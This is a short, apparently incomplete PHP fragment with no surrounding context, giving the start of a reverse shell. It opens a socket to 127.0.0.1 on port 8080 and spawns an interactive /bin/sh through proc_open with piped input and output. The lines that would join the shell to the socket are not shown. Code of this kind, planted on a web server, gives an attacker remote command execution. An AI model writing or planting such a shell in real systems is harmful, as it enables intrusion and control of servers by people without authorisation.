<?php
$s = fsockopen("127.0.0.1", 8080);
$p = proc_open("/bin/sh -i", array(0 => array("pipe", "r"), 1 => array("pipe", "w"), 2 => array("pipe", "w")), $pipes);
